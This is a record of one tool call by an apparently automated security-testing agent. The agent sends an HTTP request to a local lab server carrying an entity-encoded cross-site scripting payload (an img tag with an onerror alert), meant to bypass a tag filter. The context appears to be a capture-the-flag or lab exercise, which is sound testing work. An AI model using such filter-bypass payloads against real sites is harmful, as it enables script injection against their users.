# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response differs from both 'Sorry you cant use that tag' AND TypeError, indicating entity-encoded tags bypass filter and browser executes","directly_call_identifier":"try_html_entity_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u0026#60;img src=x onerror=alert('XSS')\u0026#62;","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32801/page"}}
```

